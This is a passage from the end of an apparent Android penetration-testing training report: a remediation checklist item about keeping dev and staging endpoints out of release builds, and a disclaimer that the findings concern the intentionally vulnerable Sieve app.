- [ ] **V14** — Use `BuildConfig` fields for environment-specific endpoints. Strip dev/staging URLs from release builds.

---

*This document is for authorized security training only. All findings are against an intentionally vulnerable app (`com.mwr.example.sieve`) designed for pentesting education.*
